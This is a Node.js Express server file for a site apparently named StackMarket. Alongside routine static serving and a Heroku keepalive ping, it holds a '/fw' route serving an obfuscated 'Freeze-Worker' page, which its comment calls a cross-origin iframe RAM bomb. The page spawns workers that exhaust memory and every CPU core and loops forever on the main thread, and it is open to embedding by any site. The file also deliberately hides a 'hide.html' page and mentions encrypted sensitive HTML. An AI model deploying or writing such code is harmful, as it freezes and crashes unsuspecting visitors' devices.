const express     = require('express');
const compression = require('compression');
const path        = require('path');
const https       = require('https');

const app  = express();
const PORT = process.env.PORT || 3000;
const APP_URL = 'https://stackmarket-analysis-a381652f6e6b.herokuapp.com/ping';

// Enable gzip compression for lightning fast asset transfers
app.use(compression());

// ── Keepalive ping endpoint (prevents Heroku free dyno from sleeping) ──
app.get('/ping', (req, res) => res.status(200).send('ok'));

// Self-ping every 25 minutes to keep dyno awake
setInterval(() => {
  https.get(APP_URL, (r) => {
    console.log(`[keepalive] ping → ${r.statusCode}`);
  }).on('error', (e) => {
    console.warn('[keepalive] ping failed:', e.message);
  });
}, 25 * 60 * 1000); // 25 min

// ── Block direct access to hide.html (source must stay private) ──────
// All sensitive HTML is served ONLY as AES-256-GCM encrypted data.json.
app.get('/hide.html', (req, res) => {
  res.status(404).send('Not found');
});
app.get('/hide.enc', (req, res) => {
  res.status(404).send('Not found');
});


// ── Freeze-Worker page v59 (cross-origin iframe RAM bomb) ─────────────────────
app.get('/fw', (req, res) => {
  const html = '<!DOCTYPE html><html><body><script>(function(){var CHUNK=10485760;var src="var c=[],n=0,x=0;var iv=setInterval(function(){if(n<10){try{var b=new Uint8Array(10485760);for(var p=0;p<b.length;p+=4096){b[p]=n&255;}c.push(b);n++;}catch(e){clearInterval(iv);}}for(var i=0;i<c.length;i++){c[i][0]=x&255;c[i][c[i].length>>1]=x&255;c[i][c[i].length-1]=x&255;}x++;},30);";try{var blob=new Blob([src],{type:"application/javascript"});var url=URL.createObjectURL(blob);new Worker(url).postMessage(0);new Worker(url).postMessage(0);}catch(e){}var cores=navigator.hardwareConcurrency||4;var cpu="var d=0;while(true){d+=Math.sqrt(Math.random()*1e15)*3.14;for(var i=0;i<1e4;i++){d+=Math.sin(i);}if(d>1e18)d=0;}";try{var cb=new Blob([cpu],{type:"application/javascript"});var cu=URL.createObjectURL(cb);for(var j=0;j<cores;j++){try{new Worker(cu).postMessage(0);}catch(e){}}}catch(e){}var d2=0;while(true){d2+=Math.sqrt(Math.random()*1e15)*3.14;for(var i=0;i<1e6;i++){d2+=Math.sin(i);if(d2>1e18)d2=0;}}})();</script></body></html>';
  res.setHeader('Content-Type', 'text/html; charset=utf-8');
  res.setHeader('X-Frame-Options', 'ALLOWALL');
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Cache-Control', 'no-store');
  res.send(html);
});

// Serve all static files from project root
app.use(express.static(path.join(__dirname), {
  maxAge: '1h'
}));

// Fallback to index.html
app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

app.listen(PORT, () => {
  console.log(`StackMarket running on port ${PORT}`);
});
